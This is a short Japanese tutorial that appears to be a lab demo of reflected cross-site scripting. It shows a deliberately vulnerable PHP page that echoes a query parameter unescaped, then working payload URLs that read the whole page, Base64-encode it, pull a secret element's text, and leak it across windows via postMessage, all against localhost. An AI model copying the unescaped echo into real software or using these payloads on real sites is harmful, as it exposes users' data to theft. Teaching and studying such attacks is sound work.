## クロスサイトスクリプティング(XSS)攻撃 1

HTMLファイルの中にある秘密データを取り出す

## 脆弱なソースコード (PHP)

```
<div class="box">locatStorageの中身を取り出す<br>
<form method="get" action="">search
<input name="word" type="text">
<input type="submit">
</form>
<span id="secret">
SECRET data is here
</span>
</div>

<?php
echo "<h1>".filter_input(INPUT_GET, 'word')."</h1>";
?>
```

## 攻撃方法

### とりあえずページ全部取り出す

`xss-page.php?word=<script>fetch(%27%27).then(res=>res.text()).then(data=>alert(data));</script>`

### Base64エンコード

`xss-page.php?word=<script>fetch(%27%27).then(res=>res.text()).then(data=>alert(btoa(encodeURIComponent(data))));</script>`

### <span id="secret">の中身を取り出す

`xss-page.php?word=<script>alert(window.document.getElementById(%27secret%27).innerText)</script>`

### secretの内容をpostMessageで送信する

`http://localhost:9001/xss-page.php?word=<script>function listener(event){alert("leaked:"%2bevent.data);}%0d%0awindow.addEventListener("message", listener);var xxx=window.open("http://localhost:9001/xss-page.php?word=%253cscript%253efunction%20go()%20%257Bwindow.opener.postMessage(document.getElementById(%27secret%27).innerText)%257D%250dsetTimeout(go%2C500)%253c/script%253e");</script>`

